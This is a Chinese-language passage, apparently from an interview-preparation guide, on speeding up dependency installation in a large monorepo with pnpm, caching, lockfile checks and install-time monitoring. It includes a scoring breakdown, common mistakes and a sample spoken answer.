1. 记录每次 install 耗时。
2. 分析慢的原因（网络、IO、依赖数量）。
3. 设置性能回归告警。

**评分维度**：
- 包管理器选择（15%）
- 缓存策略（20%）
- 依赖治理（15%）
- 安装优化（20%）
- 安全校验（15%）
- 监控（15%）

**常见错误**：
- 为了速度跳过 integrity 校验
- 不治理依赖，只增加缓存

**口头回答版**：
> 大型 Monorepo install 优化用 pnpm，缓存 store 和 modules.yaml，统一公共依赖版本，清理未用依赖。安装时用 frozen-lockfile 避免重解析，但别跳过 integrity 校验。CI 校验 lockfile 一致性，私有 registry 做 HTTPS 和签名。监控 install 耗时，发现回归及时告警。

---
